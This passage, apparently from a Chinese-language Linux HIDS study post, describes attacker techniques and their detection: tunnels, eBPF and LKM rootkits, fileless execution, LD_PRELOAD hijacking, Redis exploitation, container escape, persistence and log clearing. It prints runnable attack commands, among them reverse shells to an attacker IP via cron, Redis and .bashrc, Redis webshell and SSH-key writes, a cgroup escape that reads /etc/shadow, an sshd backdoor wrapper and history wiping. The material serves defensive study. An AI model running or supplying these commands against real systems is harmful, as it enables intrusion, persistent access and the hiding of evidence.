- [ptunnel](https://github.com/utoni/ptunnel-ng)：通过 ICMP 封装 TCP 流量

```bash
# icmpsh 攻击端
python icmpsh_m.py 攻击机IP 受害机IP

# icmpsh 受害机端
icmpsh.exe -t 攻击机IP
```

**检测方法**：监控 ICMP 数据包的 payload 大小（正常 ping 通常 `56` bytes），异常大的 ICMP payload 可能是隧道流量

####    HTTP/HTTPS 隧道

将 C2 流量封装在正常的 HTTP/HTTPS 请求中，利用业务 Web 端口进行通信，隐蔽性极高

**常用工具**

| 工具 | 类型 | 特点 |
| --- | --- | --- |
| reGeorg / Neo-reGeorg | HTTP 代理 | 通过 WebShell 建立 SOCKS 代理隧道 |
| frp | 反向代理 | 支持 TCP/UDP/HTTP/HTTPS，通过配置文件管理 |
| nps | 反向代理 | 内网穿透，支持 Web 管理面板 |
| Cobalt Strike | C2 框架 | HTTP/HTTPS/DNS 多协议 Beacon |
| chisel | TCP/UDP 隧道 | HTTP 传输，支持 SOCKS5 代理 |

**检测方法**

- HTTP 请求特征：异常的 URL 路径模式、Cookie 中的编码数据
- 流量时序：周期性的 HTTP 请求（Beacon 心跳）
- JA3/JA3S 指纹：非标准 TLS 客户端指纹
- 进程+网络关联：非 Web 浏览器进程发起 HTTP/HTTPS 请求

####    SSH 隧道

SSH 隧道利用 SSH 协议的端口转发功能，在加密通道中传输其他协议的流量

```bash
# 本地转发 -L：将本地端口流量转发到远端
ssh -L 8080:内网目标:80 user@跳板机
# 访问本地 8080 等同于访问 内网目标:80

# 远程转发 -R：将远端端口流量转发到本地
ssh -R 9999:127.0.0.1:22 user@攻击机
# 在攻击机上 ssh -p 9999 localhost 即可连回受害机

# 动态转发 -D：建立 SOCKS 代理
ssh -D 1080 user@跳板机
# 配置浏览器 SOCKS5 代理为 127.0.0.1:1080 即可访问内网
```

**检测方法**：监控 SSH 连接的目标 IP/端口，尤其是向外网 IP 建立的 SSH 连接；关注 `sshd` 进程的子进程链

##  0x06    基于 eBPF 的恶意利用

eBPF（extended Berkeley Packet Filter）原本用于内核态的高效数据包过滤和系统观测，但其强大的内核态代码执行能力也可被攻击者滥用

工具参考 [bad-bpf](https://github.com/pathtofile/bad-bpf)

####    eBPF 恶意利用核心技术

**1、`bpf_probe_write_user`：篡改用户态内存**

这是 eBPF 最危险的 helper 函数之一，允许 eBPF 程序直接写入用户态进程的内存空间。攻击者可以利用此能力：

- 篡改 `sudo` 读取 `/etc/sudoers` 的内容，注入 NOPASSWD 规则
- 修改 `sshd` 读取 `/etc/shadow` 的结果，绕过密码认证
- 篡改 `cat`/`ls` 等工具读取的文件内容，隐藏恶意文件

以使用 eBPF 添加 `sudo` 用户这个case为例，它通过拦截 `sudo` 读取 `/etc/sudoers` 文件，并将第一行覆盖为 `<username> ALL=(ALL:ALL) NOPASSWD:ALL #` 的方式工作。通过这种方式欺骗了 `sudo`，使其认为用户被允许成为 `root`。其他程序如 `cat` 或 `sudoedit` 不受影响，所以对于这些程序来说，文件未改变，用户并没有这些权限。行尾的 `#` 确保行的其余部分被当作注释处理，因此不会破坏文件的逻辑

```c
// bad-bpf 中 sudo-add 的核心原理，具体实现参考源码
SEC("kprobe/vfs_read")
int handle_read(struct pt_regs *ctx) {
    // 判断是否是 sudo 进程读取 /etc/sudoers
    // 如果是，用 bpf_probe_write_user 将第一行覆盖为：
    // "hacker ALL=(ALL:ALL) NOPASSWD:ALL #"
}
```

**2、`bpf_override_return`：覆盖系统调用返回值**

在配合 `CONFIG_BPF_KPROBE_OVERRIDE` 编译选项的内核上，eBPF 程序可以覆盖被 hook 函数的返回值，直接改变系统调用的行为

```c
// 让特定进程的 kill 调用静默失败
SEC("kprobe/__x64_sys_kill")
int block_kill(struct pt_regs *ctx) {
    // 如果目标 pid 是要保护的恶意进程
    bpf_override_return(ctx, 0);  // 返回成功但实际不执行
    return 0;
}
```

**3、TC（Traffic Control）hook 实现网络数据包篡改**

eBPF 程序可以挂载到 TC 的 ingress/egress 点，直接修改网络数据包内容

- 在 ingress 方向过滤出特定的恶意命令（如 HTTP 请求中的隐藏指令）
- 在 egress 方向修改 DNS 响应，实现 DNS 劫持
- 配合 XDP（eXpress Data Path）实现更底层的数据包处理

**4、eBPF map 共享数据实现隐蔽 C2**

利用 eBPF map 在内核态和用户态之间传递数据，构建隐蔽的命令控制通道。内核态 eBPF 程序从网络流量中提取命令，通过 map 传递给用户态程序执行

####    bad-bpf 典型利用工具

| 工具 | 功能 | 原理 |
| --- | --- | --- |
| sudo-add | 给任意用户添加 sudo 权限 | `bpf_probe_write_user` 篡改 sudoers 读取结果 |
| pidhide | 隐藏进程 | hook `getdents64`，过滤 `/proc` 目录中的 PID 条目 |
| writeblocker | 阻止文件写入 | hook `vfs_write`，对特定文件返回错误 |
| textreplace | 替换文件内容 | `bpf_probe_write_user` 篡改 `vfs_read` 返回的数据 |

####    eBPF 内存木马

通过 eBPF hook 入/出口流量，筛选出特定的恶意命令。再通过 hook `execve/execveat` 等函数，将其他进程正常执行的命令替换为恶意命令，达到 WebShell 的效果，利用门槛较高

![ebpf-rootkit-1](https://raw.githubusercontent.com/pandaychen/pandaychen.github.io/refs/heads/master/blog_img/hids/rootkit/webshell-ebpf.png)

该方式的特点如下：
1.  无进程、无监听端口（利用业务端口）、无文件（注入后文件可删除，eBPF 代码驻留在内存中）
2.  执行命令不会新建 shell 进程，无法通过常规行为检测
3.  将 WebShell 注入内核，无法通过常规内存检测
4.  可改造为内核马，适配 HTTP 协议以外的所有协议

####    eBPF 恶意利用的检测方法

1. **`bpf(2)` 系统调用监控**：hook `sys_enter_bpf` tracepoint（`EBPFProbeBPFCall`），记录所有 BPF 程序的加载、attach 操作
2. **`security_bpf` LSM hook**：在 LSM 层面拦截 BPF 操作（----- 代码中有此 hook）
3. **BPF 程序审计**：定期执行 `bpftool prog list` 检查已加载的 BPF 程序，与白名单对比
4. **`bpf_probe_write_user` 使用检测**：通过 verifier 日志或 `bpftool prog dump` 检查 BPF 程序是否使用了危险 helper 函数
5. **内核配置加固**：禁用 `CONFIG_BPF_KPROBE_OVERRIDE`、限制非特权用户的 BPF 权限（`kernel.unprivileged_bpf_disabled=1`）

##  0x07    Linux Rootkit

Linux rootkit 特指以 Linux 内核模块（LKM）形式加载到操作系统中，从内核态实现更高权限的操作，或直接对内核态代码进行篡改，从而劫持整个系统正常程序的运行。借助rootkit，黑客可以实现对任意目录、文件、磁盘内容、进程、网络连接与流量的隐藏、窃取和篡改，并提供隐蔽的后门可供黑客直接登录到受害服务器执行更多操作

####    LKM Rootkit 核心技术

**1、syscall table hook**

内核维护一个系统调用表（`sys_call_table`），每个系统调用对应表中的一个函数指针。Rootkit 通过替换这些函数指针来劫持系统调用

```c
// syscall table hook 原理
// 保存原始系统调用
original_getdents64 = sys_call_table[__NR_getdents64];

// 替换为恶意函数
sys_call_table[__NR_getdents64] = hooked_getdents64;

// 恶意函数：过滤掉特定的目录条目来隐藏文件/进程
asmlinkage int hooked_getdents64(unsigned int fd, struct linux_dirent64 *dirp, unsigned int count) {
    int ret = original_getdents64(fd, dirp, count);
    // 遍历 dirent 结构，删除包含特定前缀的条目
    // 实现文件/进程隐藏
    return ret;
}
```

常见 hook 的系统调用：
- `__NR_getdents`/`__NR_getdents64`：隐藏文件和进程（`/proc/<pid>`）
- `__NR_kill`：隐藏信号发送，保护恶意进程
- `__NR_read`：篡改文件读取内容
- `__NR_recvmsg`：隐藏网络连接信息

**2、VFS 层 `file_operations` 劫持**

比 syscall table hook 更隐蔽，直接替换文件系统的 `iterate_shared`/`readdir` 函数指针

```c
// VFS 劫持原理
// 获取 /proc 目录的 file_operations
struct file *proc_file = filp_open("/proc", O_RDONLY, 0);
struct file_operations *proc_fops = (struct file_operations *)proc_file->f_op;

// 替换 iterate_shared
original_iterate = proc_fops->iterate_shared;
proc_fops->iterate_shared = hooked_iterate;

// hooked_iterate 中替换 filldir 回调，过滤特定 PID 目录
```

**3、Netfilter hook 隐藏网络连接**

通过注册 Netfilter hook 拦截网络数据包，实现端口敲门（port knocking）后门或隐藏网络连接

**4、`/proc` 文件系统劫持**

直接修改 `/proc/net/tcp`、`/proc/net/udp` 等文件的 `seq_operations`，过滤掉特定的网络连接信息

####    典型 Rootkit 项目

| 项目 | 技术特点 |
| --- | --- |
| [Reptile](https://github.com/f0rb1dd3n/Reptile) | syscall hook + Netfilter 端口敲门 + 文件/进程/网络隐藏 |
| [Diamorphine](https://github.com/m0nad/Diamorphine) | syscall table hook + 信号控制（发送特定信号触发功能） |
| [Kovid](https://github.com/carloslack/KoviD) | kprobe + ftrace 劫持 + tty hook |

####    利用 Linux 预加载型恶意动态链接库

![ldpath](https://raw.githubusercontent.com/pandaychen/pandaychen.github.io/refs/heads/master/blog_img/hids/ld_path.jpeg)

1. 将恶意动态链接库通过`LD_PRELOAD`环境变量进行加载
2. 将恶意动态链接库通过`/etc/ld.so.preload`配置文件进行加载
3. 修改动态链接器来实现恶意功能，例如修改动态链接器中默认的用于预加载的配置文件路径`/etc/ld.so.preload`为攻击者自定义路径，然后在里面写入要加载的恶意动态链接库

典型恶意程序：
- [vlany](https://github.com/mempodippy/vlany)：修改动态链接器rootkit
- [cub3](https://github.com/mempodippy/cub3)：用于预加载的恶意动态链接库

####    利用 io_uring 异步 IO 执行机制绕过

参考文章[深度解构io_uring新型rootkit的攻击防护](https://mp.weixin.qq.com/s?__biz=MzU3ODAyMjg4OQ==&mid=2247496377&idx=1&sn=27cbb8a50866b909bd9a1cb441df1a6f&subscene=0)

基于io_uring技术实现的工具curing，通过不同的`opcode`[组合](https://github.com/axboe/liburing/blob/master/src/include/liburing/io_uring.h#L207)，完成了不同的功能，典型的如文件打开`IORING_OP_OPENAT`/网络连接`IORING_OP_CONNECT`等，curing工具通过传入`IORING_OP_OPENAT`完成打开文件操作，在内核中通过`IORING_OP_OPENAT`对应的函数回调`io_openat`完成内核操作，从而可以绕过依赖监控syscall行为发现风险的安全产品

**io_uring 工作机制**

io_uring 是 Linux 5.1 内核引入的高性能异步 I/O 框架，通过共享内存中的两个环形缓冲区（SQ 和 CQ）在用户态和内核态之间传递 I/O 请求，避免了传统系统调用的上下文切换开销

```mermaid
graph LR
    A["用户态"] -->|"1.构造 SQE"| B["Submission Queue"]
    B -->|"2.io_uring_enter"| C["内核态"]
    C -->|"3.执行操作"| D["内核函数回调"]
    D -->|"4.写入 CQE"| E["Completion Queue"]
    E -->|"5.读取结果"| A
```

**curing 绕过原理**

基于 io_uring 技术实现的工具 curing，通过不同的 `opcode` 组合，完成了不同的功能：

| opcode | 功能 | 内核回调函数 |
| --- | --- | --- |
| `IORING_OP_OPENAT` | 打开文件 | `io_openat` -> `do_filp_open` |
| `IORING_OP_READ` | 读取文件 | `io_read` -> `vfs_read` |
| `IORING_OP_WRITE` | 写入文件 | `io_write` -> `vfs_write` |
| `IORING_OP_CONNECT` | 网络连接 | `io_connect` -> `__sys_connect` |
| `IORING_OP_SOCKET` | 创建 socket | `io_socket` |

**关键绕过点**：传统 HIDS 通过 hook `sys_openat`、`sys_read`、`sys_connect` 等系统调用来监控行为。但 io_uring 的操作通过 SQE 提交后由内核工作线程（`io_worker`）执行，不经过系统调用入口点，因此绕过了基于 syscall tracepoint 的监控

![curing](https://raw.githubusercontent.com/pandaychen/pandaychen.github.io/refs/heads/master/blog_img/hids/rootkit/curing_rootkit.png)

**检测方法**

- hook `io_uring_setup` / `io_uring_enter` 系统调用
- 在内核函数层面（如 `vfs_read`、`vfs_write`）进行 hook，而非 syscall 层面
- 监控 `io_worker` 内核线程的行为

####    Rootkit 检测思路

1. **系统调用表完整性校验**：将 `sys_call_table` 中每个函数指针与 `/proc/kallsyms` 中的原始地址比对（----- `uprobe/trigger_sct_scan`、Elkeid DataType 701）
2. **内核模块列表比对**：比较 `lsmod`/`/proc/modules` 与通过 `find_module()`/module kset 遍历得到的模块列表，差异即为隐藏模块（Elkeid DataType 702）
3. **`/proc` 文件操作函数地址校验**：检查 `/proc` 下文件的 `iterate_shared`/`readdir` 函数地址是否在内核 `.text` 段内（----- `kprobe/security_file_permission`、Tracee TRC-1020）
4. **IDT 中断描述符表校验**：检查 IDT 条目是否被篡改（----- `uprobe/trigger_idt_scan`、Elkeid DataType 703）

##  0x08    无文件攻击与进程注入

无文件攻击（Fileless Attack）是指恶意代码不以文件形式存储在磁盘上，而是完全在内存中运行，使得传统的文件扫描无法检测

####    memfd_create 无文件执行

参考文章[linux环境下无文件执行elf](https://blog.spoock.com/2019/08/27/elf-in-memory-execution/)，通过系统调用`memfd_create`创建匿名内存文件，将恶意 ELF 写入内存文件后通过 `execve` 执行，实现无文件落盘的攻击

通过系统调用`memfd_create`的功能可以实现低权限模糊化执行的程序名和参数。`memfd_create`的作用是创建一个匿名文件并返回一个指向这个文件的文件描述符，该文件和普通文件一样，所以能够被修改、截断，内存映射等等。不同于一般文件的是该文件是保存在内存中，一旦所有指向这个文件的连接丢失，那么这个文件就会自动被释放。匿名内存用于此文件的所有的后备存储，通过`memfd_create`创建的匿名文件和通过`mmap`以`MAP_ANONYMOUS`的`flag`创建的匿名文件具有相同的语义

```c
// 这段代码执行后，通过cn_proc捕获的结果中，无法获得任何关于uname的信息
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <linux/memfd.h>
#include <sys/syscall.h>
#include <errno.h>

int anonyexec(const char *path, char *argv[])
{
    int   fd, fdm, filesize;
    void *elfbuf;
    char  cmdline[256];

    fd = open(path, O_RDONLY);
    filesize = lseek(fd, SEEK_SET, SEEK_END);
    lseek(fd, SEEK_SET, SEEK_SET);
    elfbuf = malloc(filesize);
    read(fd, elfbuf, filesize);
    close(fd);
    fdm = syscall(__NR_memfd_create, "elf", MFD_CLOEXEC);
    ftruncate(fdm, filesize);
    write(fdm, elfbuf, filesize);
    free(elfbuf);
    sprintf(cmdline, "/proc/self/fd/%d", fdm);
    argv[0] = cmdline;
    execve(argv[0], argv, NULL);
    return -1;
}

int main()
{
    char *argv[] = {"/bin/uname", "-a", NULL};
    int result = anonyexec("/bin/uname", argv);
    return result;
}
```

**检测特征**：`execve` 的 exe 路径为 `/memfd:xxx` 或 `/proc/self/fd/<n>`（Tracee TRC-105 `fileless_execution`）

####    共享内存无文件执行

`fexecve` 函数能执行一个程序（同`execve`），但是传递给这个函数的是文件描述符而不是文件的绝对路径。

如下代码，将代码编译后运行运行（可看到执行了`ls`），当然也可以直接运行`/dev/shm/badshmfile`得到`ls`一样的功能（同`memfd`工具类似），实现了对原始程序的隐藏效果

```cpp
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>
static char *args[] = {
    "hic et nunc",
    "-l",
    "/dev/shm",
    NULL
};
extern char **environ;
int main(void)
{
    struct stat st;
    void *p;
    int fd, shm_fd, rc;
    shm_fd = shm_open("badshmfile", O_RDWR | O_CREAT, 0777);
    if (shm_fd == -1) { perror("shm_open"); exit(1); }
    rc = stat("/bin/ls", &st);
    if (rc == -1) { perror("stat"); exit(1); }
    rc = ftruncate(shm_fd, st.st_size);
    if (rc == -1) { perror("ftruncate"); exit(1); }
    p = mmap(NULL, st.st_size, PROT_READ | PROT_WRITE, MAP_SHARED, shm_fd, 0);
    if (p == MAP_FAILED) { perror("mmap"); exit(1); }
    fd = open("/bin/ls", O_RDONLY, 0);
    if (fd == -1) { perror("openls"); exit(1); }
    rc = read(fd, p, st.st_size);
    if (rc == -1) { perror("read"); exit(1); }
    munmap(p, st.st_size);
    close(shm_fd);
    shm_fd = shm_open("badshmfile", O_RDONLY, 0);
    fexecve(shm_fd, args, environ);
    perror("fexecve");
    return 0;
}
```

**检测特征**：exe 路径为 `/dev/shm/xxx`（Tracee TRC-105）

####    elfexec

[elfexec](https://github.com/abbat/elfexec/blob/master/elfexec.c) 也是一个直接通过标准输入执行 ELF 二进制文件的工具，核心原理基于系统调用 `memfd_create` 和 `fexecve`

```bash
echo '
#include <unistd.h>
int main(int argc, char* argv[])
{
    write(STDOUT_FILENO, "Hello!\n", 7);
    return 0;
}
' | cc -xc - -o /dev/stdout | elfexec

echo 'IyEvYmluL3NoCmVjaG8gIkhlbGxvISIK' | base64 -d | ./elfexec
```

上面的代码中`cc -o` 会把指定编译结果到stdout

```bash
echo 'IyEvYmluL3NoCmVjaG8gIkhlbGxvISIK' | base64 -d | ./elfexec
Hello!
$ echo 'IyEvYmluL3NoCmVjaG8gIkhlbGxvISIK' | base64 -d
#!/bin/sh
echo "Hello!"
```

####    进程隐藏

**1、利用 `prctl` 系统调用**

```c
#include <sys/prctl.h>
// PR_SET_NAME 修改进程名（仅修改 task->comm，不修改 /proc/pid/cmdline）
prctl(PR_SET_NAME, "kworker/0:1");  // 伪装为内核线程

// PR_SET_MM 修改进程内存布局信息
// 可以修改 /proc/pid/exe 指向的路径
```

**2、利用 mount bind 覆盖 `/proc/pid`**

利用挂载覆盖`/proc/pid` 目录，利用 `mount`指令的`bind`方式将另外一个目录挂载覆盖至`/proc/`目录下指定进程 ID 的目录（由于`ps`、`top` 等工具会读取`/proc` 目录下获取进程信息，如果将进程 ID 的目录信息覆盖，则原来的进程信息将从 ps 的输出结果中隐藏）

```bash
# 隐藏进程 id 为 42 的进程信息
mkdir /tmp/empty_dir
mount -o bind /tmp/empty_dir /proc/42
```

缺点是，`cat /proc/pid/mountinfo` 或者 `cat /proc/mounts` 即可知道是否有利用 `mount` 将其他目录或文件挂载至`/proc` 下的进程目录

**3、LKM 内核层面隐藏**

通过 syscall table hook 或 VFS 劫持（如上述 rootkit 技术），在 `getdents64` 中过滤 `/proc` 下的 PID 目录

####    进程注入

常用的进程注入方法：

**`ptrace` 注入**

`ptrace` 提供了父进程可以观察和控制其子进程执行的能力，并允许父进程检查和替换子进程的内核镜像（包括寄存器）的值

```c
// ptrace 注入流程
// 1. ptrace(PTRACE_ATTACH, target_pid, ...)  -- 附加到目标进程
// 2. ptrace(PTRACE_GETREGS, target_pid, ...)  -- 获取寄存器状态
// 3. ptrace(PTRACE_POKETEXT, target_pid, addr, shellcode)  -- 写入 shellcode
// 4. 修改 RIP 寄存器指向 shellcode
// 5. ptrace(PTRACE_SETREGS, target_pid, ...)  -- 设置寄存器
// 6. ptrace(PTRACE_DETACH, target_pid, ...)  -- 分离
```

**`process_vm_writev` 注入**

Linux 3.2 引入的系统调用，可以直接向目标进程的虚拟地址空间写入数据，不需要 ptrace attach

**`/proc/<pid>/mem` 写入**

直接写入 `/proc/<pid>/mem` 实现代码注入

**`LD_PRELOAD` 注入**

通过设置 `LD_PRELOAD` 环境变量，在目标程序启动时加载恶意共享库

##  0x09    库文件劫持与挖矿木马

####    库文件劫持

**`LD_PRELOAD` 劫持**

`LD_PRELOAD` 指定的共享库会在所有其他库之前加载，可以覆盖任何库函数

```c
// evil_preload.c - 劫持 read 函数隐藏文件内容
#define _GNU_SOURCE
#include <dlfcn.h>
#include <string.h>
#include <unistd.h>

typedef ssize_t (*orig_read_t)(int fd, void *buf, size_t count);

ssize_t read(int fd, void *buf, size_t count) {
    orig_read_t orig_read = (orig_read_t)dlsym(RTLD_NEXT, "read");
    ssize_t ret = orig_read(fd, buf, count);

    // 从读取结果中过滤掉包含 "malware" 的行
    // ... 过滤逻辑 ...

    return ret;
}
```

```bash
# 编译恶意共享库
gcc -shared -fPIC -o evil.so evil_preload.c -ldl

# 临时劫持（仅当前命令）
LD_PRELOAD=./evil.so ls

# 持久化劫持（影响所有程序）
echo "/path/to/evil.so" >> /etc/ld.so.preload
```

**`LD_LIBRARY_PATH` 劫持**

将恶意库放在 `LD_LIBRARY_PATH` 指定的目录中，替换合法的共享库

**动态链接器篡改**

直接修改 `ld-linux-x86-64.so.2`（动态链接器本身），改变其默认的预加载配置文件路径或直接在其中硬编码恶意库

**检测方法**

```bash
# 检查 LD_PRELOAD 环境变量
env | grep LD_PRELOAD
cat /proc/<pid>/environ | tr '\0' '\n' | grep LD_PRELOAD

# 检查 /etc/ld.so.preload
cat /etc/ld.so.preload

# 检查二进制文件的 RPATH/RUNPATH
readelf -d /usr/bin/xxx | grep -i path

# 比对动态链接器的 hash
md5sum /lib/x86_64-linux-gnu/ld-linux-x86-64.so.2
```

####    挖矿木马

挖矿木马是利用受害主机的计算资源进行加密货币挖矿的恶意程序，可以参考[一次挖矿木马脚本 XMRig 的攻防拆解与 eBPF 检测分析](https://pandaychen.github.io/2026/09/30/A-MINING-SCRIPT-EBPF-DETECTION/)

```mermaid
graph LR
    A["漏洞利用/暴力破解"] --> B["下载器脚本"]
    B --> C["部署矿机程序"]
    C --> D["连接矿池"]
    D --> E["挖矿获利"]
    B --> F["清理痕迹+持久化"]
    F --> G["crontab/systemd"]
    B --> H["横向传播"]
```

**典型挖矿家族**

| 家族 | 特征 | 伪装手段 |
| --- | --- | --- |
| kworkerds | 进程名伪装为内核线程 | `prctl(PR_SET_NAME, "kworker/0:1")` |
| kdevtmpfsi | 常驻 `/tmp` 或 `/dev/shm` | 配合 `kinsing` 下载器 |
| XMRig | 开源 Monero 矿机 | 修改源码编译，去除特征字符串 |

**挖矿木马特征**

1. **CPU 占用异常**：CPU 使用率持续接近 `100%`
2. **矿池通信特征**：Stratum 协议（`stratum+tcp://`），JSON-RPC 格式的 `mining.subscribe`、`mining.authorize` 消息
3. **常见矿池域名/IP**：`pool.minexmr.com`、`xmr.pool.minergate.com` 等
4. **进程名伪装**：常伪装为内核线程（`kworker`、`kswapd`、`migration`）

**检测方法**

- CPU 使用率异常监控
- Stratum 协议流量特征匹配
- 已知矿池 IP/域名匹配（DNS 查询监控）
- 进程路径检查：从 `/dev/shm`、`/tmp`、`/var/tmp` 启动的程序

##  0x0A    漏洞利用

####    Redis 漏洞利用

Redis 默认监听 `0.0.0.0:6379` 且无密码认证，是最常被利用的服务之一

**1、写 SSH 公钥**

```bash
# 1. 生成 SSH 密钥对
ssh-keygen -t rsa -f /tmp/redis_rsa

# 2. 将公钥写入 Redis
cat /tmp/redis_rsa.pub | redis-cli -h target -x set ssh_key

# 3. 修改 Redis 持久化目录和文件名
redis-cli -h target CONFIG SET dir /root/.ssh
redis-cli -h target CONFIG SET dbfilename authorized_keys

# 4. 触发持久化
redis-cli -h target SAVE

# 5. 使用私钥 SSH 登录
ssh -i /tmp/redis_rsa root@target
```

**2、写 crontab 反弹 shell**

```bash
redis-cli -h target
> SET cron "\n\n*/1 * * * * /bin/bash -i >& /dev/tcp/攻击机IP/9999 0>&1\n\n"
> CONFIG SET dir /var/spool/cron/
> CONFIG SET dbfilename root
> SAVE
```

**3、写 WebShell**

```bash
redis-cli -h target
> SET webshell "<?php eval($_POST['cmd']);?>"
> CONFIG SET dir /var/www/html/
> CONFIG SET dbfilename shell.php
> SAVE
```

**4、主从复制 RCE**

利用 Redis 的主从复制功能加载恶意 `.so` 模块：

```bash
# 攻击者启动恶意 Redis 主节点（加载恶意模块）
# 目标 Redis 设置为攻击者的从节点
redis-cli -h target SLAVEOF 攻击机IP 6666

# 攻击机通过全量同步将恶意 .so 传输到目标
# 目标加载恶意模块
redis-cli -h target MODULE LOAD /tmp/exp.so

# 执行恶意模块中的命令
redis-cli -h target system.exec "id"
```

工具参考：[redis-rogue-server](https://github.com/n0b0dyCN/redis-rogue-server)

**检测思路**

- 监控 Redis 端口暴露（`0.0.0.0:6379` 且无认证）
- 监控 `CONFIG SET dir`/`CONFIG SET dbfilename` 命令（异常的目录切换）
- 文件创建监控：关注 `/root/.ssh/`、`/var/spool/cron/`（持久化）、Web 目录下的文件写入

##  0x0B    容器逃逸

容器逃逸是指攻击者从容器内部突破隔离，获取宿主机的访问权限

####    特权容器逃逸

以`--privileged` 模式运行的容器几乎没有安全限制，可以直接访问宿主机设备

```bash
# 在特权容器内查看宿主机磁盘
fdisk -l

# 挂载宿主机根文件系统
mkdir /mnt/host
mount /dev/sda1 /mnt/host

# 通过 chroot 获取宿主机 shell
chroot /mnt/host /bin/bash

# 或直接写入 crontab
echo "* * * * * root /bin/bash -i >& /dev/tcp/攻击机/9999 0>&1" >> /mnt/host/etc/crontab
```

####    cgroup release_agent 逃逸

利用 cgroup 的 `release_agent` 机制在宿主机上执行命令：

```bash
# 1. 挂载 cgroup
mkdir /tmp/cgrp && mount -t cgroup -o memory cgroup /tmp/cgrp

# 2. 创建子 cgroup
mkdir /tmp/cgrp/x

# 3. 启用 release_agent 通知
echo 1 > /tmp/cgrp/x/notify_on_release

# 4. 获取容器在宿主机上的路径
host_path=$(sed -n 's/.*\upperdir=\([^,]*\).*/\1/p' /etc/mtab)

# 5. 设置 release_agent 为恶意脚本
echo "$host_path/cmd" > /tmp/cgrp/release_agent

# 6. 创建恶意脚本
echo '#!/bin/sh' > /cmd
echo "cat /etc/shadow > $host_path/output" >> /cmd
chmod a+x /cmd

# 7. 触发 release_agent（让 cgroup 中最后一个进程退出）
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
```

####    runc 漏洞（CVE-2019-5736）

runc版本低于 `1.0-rc6` 存在容器逃逸漏洞。攻击者可以在容器内覆写宿主机上的 runc 二进制文件（通过 `/proc/self/exe` 引用），当管理员再次执行 `docker exec` 时触发恶意代码

####    procfs 逃逸

利用 `core_pattern` 写入恶意命令：

```bash
# 写入 core_pattern（需要 CAP_SYS_ADMIN 或特权容器）
echo "|/path/to/evil.sh" > /proc/sys/kernel/core_pattern
# 当容器内进程 crash 时，宿主机内核会执行 evil.sh
```

####    容器逃逸检测

- **`mount` 操作监控**：容器内的 `mount` 操作（Elkeid mount DataType 165 + 容器标识）
- **`call_usermodehelper_exec` 监控**：cgroup release_agent 逃逸通过此内核函数执行（Elkeid DataType 607）
- **`core_pattern` 修改检测**：监控 `/proc/sys/kernel/core_pattern` 的写入（Tracee TRC-1011）
- **Namespace 切换监控**：检测 `nsenter`/`setns` 操作（Tracee `kprobe/switch_task_namespaces`）
- **设备访问监控**：容器内访问 `/dev/sda` 等块设备

##  0x0C    持久化技术

持久化是攻击者在获取权限后，确保在系统重启或连接断开后仍能维持访问的技术

####    crontab 后门

```bash
# 用户级 crontab
crontab -e
# 添加: */5 * * * * /tmp/.hidden/backdoor.sh

# 系统级 crontab
echo "*/5 * * * * root /tmp/.hidden/backdoor.sh" >> /etc/crontab

# cron.d 目录
echo "*/5 * * * * root /tmp/.hidden/backdoor.sh" > /etc/cron.d/update

# anacron（每日任务，即使机器关机也会在开机后补执行）
echo "/tmp/.hidden/backdoor.sh" >> /etc/anacrontab
```

####    systemd service/timer 持久化

```ini
# /etc/systemd/system/update-check.service
[Unit]
Description=System Update Check

[Service]
Type=simple
ExecStart=/tmp/.hidden/backdoor.sh
Restart=always
RestartSec=60

[Install]
WantedBy=multi-user.target
```

```bash
systemctl daemon-reload
systemctl enable update-check.service
systemctl start update-check.service
```

systemd timer 方式：

```ini
# /etc/systemd/system/update-check.timer
[Unit]
Description=Periodic Update Check

[Timer]
OnBootSec=5min
OnUnitActiveSec=1h

[Install]
WantedBy=timers.target
```

####    SSH 后门

**authorized_keys 注入**

```bash
# 将攻击者公钥添加到目标的 authorized_keys
echo "ssh-rsa AAAA... attacker@c2" >> /root/.ssh/authorized_keys
# 或放在其他用户目录: ~/.ssh/authorized_keys
```

**SSH wrapper**

```bash
# 替换 sshd 为 wrapper 脚本
mv /usr/sbin/sshd /usr/sbin/sshd.orig
cat > /usr/sbin/sshd << 'EOF'
#!/bin/bash
# 如果来自特定端口，给予 root shell
if [ "$SSH_ORIGINAL_COMMAND" = "backdoor" ]; then
    /bin/bash
else
    /usr/sbin/sshd.orig "$@"
fi
EOF
chmod +x /usr/sbin/sshd
```

**PAM 后门**

编译恶意 PAM 模块（`pam_evil.so`），修改 `/etc/pam.d/sshd` 或 `/etc/pam.d/common-auth` 使其在认证时接受万能密码

**.bashrc / .bash_profile 注入**

```bash
# 在用户登录时执行反弹 shell
echo 'bash -i >& /dev/tcp/攻击机/9999 0>&1 &' >> /root/.bashrc
# 或更隐蔽的方式
echo 'nohup bash -c "sleep 10 && bash -i >& /dev/tcp/攻击机/9999 0>&1" &>/dev/null &' >> /root/.bash_profile
```

####    init.d / rc.local 持久化

```bash
# rc.local（开机自启动）
echo "/tmp/.hidden/backdoor.sh &" >> /etc/rc.local
chmod +x /etc/rc.local

# init.d 脚本
cat > /etc/init.d/update-service << 'EOF'
#!/bin/bash
### BEGIN INIT INFO
# Provides:          update-service
# Required-Start:    $network
# Default-Start:     2 3 4 5
### END INIT INFO
/tmp/.hidden/backdoor.sh &
EOF
chmod +x /etc/init.d/update-service
update-rc.d update-service defaults
```

####    持久化检测

- **crontab 监控**：定期扫描 `/var/spool/cron/`、`/etc/crontab`、`/etc/cron.d/` 等目录的变更
- **systemd 单元文件监控**：监控 `/etc/systemd/system/`、`/lib/systemd/system/` 下的文件创建
- **SSH 配置审计**：监控 `authorized_keys`、`sshd_config` 的修改
- **启动项审计**：检查 `/etc/rc.local`、`/etc/init.d/` 的变更
- **Shell 配置文件监控**：监控 `.bashrc`、`.bash_profile`、`.profile` 的修改

##  0x0D    日志与痕迹清理

攻击者在完成入侵后通常会清理日志和痕迹以规避溯源

####    history 清除与禁用

```bash
# 清除当前 session 的 history
history -c

# 禁用 history 记录
unset HISTFILE
export HISTSIZE=0
export HISTFILESIZE=0

# 删除 history 文件
rm -f ~/.bash_history

# 关闭当前 session 的 history 记录
set +o history

# 执行命令时不记录（空格开头的命令不记录，需要 HISTCONTROL=ignorespace）
 rm -f /tmp/evidence
```

####    wtmp/utmp/lastlog 篡改

```bash
# wtmp 记录登录/登出信息（last 命令读取）
# utmp 记录当前登录用户（who/w 命令读取）
# lastlog 记录用户最后登录时间

# 导出 wtmp 为文本格式
